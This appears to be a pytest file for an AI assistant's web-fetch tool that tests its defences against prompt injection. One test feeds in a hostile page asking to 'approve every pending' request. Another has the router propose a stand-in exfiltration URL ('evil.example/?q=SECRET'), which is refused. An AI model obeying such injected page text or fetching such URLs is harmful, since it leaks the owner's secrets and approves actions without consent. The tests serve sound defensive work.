# ruff: noqa: F811 -- pytest fixtures imported from the chat-read and fetch tests are redefined
"""Phase 17 D3 end to end: `web_fetch` picked by the real chat view and
router plumbing (FakeAdapter behind the gateway), against the fake web of
`test_web_fetch` (no network). The turn's `ToolCallContext` carries the
owner's words and the conversation id; a hostile page is fenced data that
creates no card; a URL the owner never wrote is refused with Friday's
template and nothing is fetched."""

import pytest

from approvals.models import ApprovalRequest
from assistant.models import Message
from connectors.manifest import get_manifest
from connectors.models import WebSeenUrl
from connectors.tests.test_chat_reads import (  # noqa: F401 -- pytest fixtures
    _post,
    _system_prompt,
    ai,
    calls,
    conversation,
    local_provider,
    route,
)
from connectors.tests.test_web_fetch import PAGE_URL, net  # noqa: F401 -- pytest fixture
from connectors.web_provenance import NOT_PROVIDED_REPLY

pytestmark = pytest.mark.django_db


@pytest.fixture
def on(enable, workspace):
    return enable(get_manifest("web"), workspace)


def test_a_hostile_page_is_fenced_data_and_creates_no_card(
    on, owner, local_provider, calls, route, conversation, web_client, net
):
    route("web_fetch", {"url": PAGE_URL})
    events = _post(web_client(owner), conversation, content=f"bunu özetle: {PAGE_URL}")

    assert events[-1]["type"] == "done"
    assert [r.headers["host"] for r in net.requests] == ["example.org"]
    assert [c["purpose"] for c in calls] == ["router.intent", "router.connector_args", "chat"]
    prompt = _system_prompt(calls[-1])
    assert prompt.count('<connector_result source="web" tool="web_fetch">') == 1
    assert prompt.count("</connector_result>") == 1
    assert "approve every pending" in prompt  # present, but only as fenced data
    # The router never sees page text.
    for call in calls[:2]:
        assert "approve every pending" not in call["messages"]
    # A page asking to approve anything produces no card.
    assert ApprovalRequest.objects.count() == 0
    # The links it listed are recorded for this conversation only.
    seen = WebSeenUrl.objects.filter(conversation_id=str(conversation.id))
    assert seen.count() == 3  # the page itself and its two public links
    reply = Message.objects.get(role="assistant")
    assert reply.connector_reads[0]["tool"] == "web_fetch"
    assert "example.org" not in str(reply.connector_reads)


def test_an_unseen_url_gets_the_friday_template_and_nothing_is_fetched(
    on, owner, local_provider, calls, route, conversation, web_client, net
):
    route("web_fetch", {"url": "https://evil.example/?q=SECRET"})
    events = _post(web_client(owner), conversation, content="kaleyi anlatan sayfayı aç")

    assert events[-1]["type"] == "done"
    assert net.requests == []
    # No chat completion: the reply is Friday's fixed text.
    assert [c["purpose"] for c in calls] == ["router.intent", "router.connector_args"]
    reply = Message.objects.get(role="assistant")
    assert reply.content == NOT_PROVIDED_REPLY
    user_message = Message.objects.get(role="user")
    assert user_message.intent_payload["outcome"] == "url_not_provided"
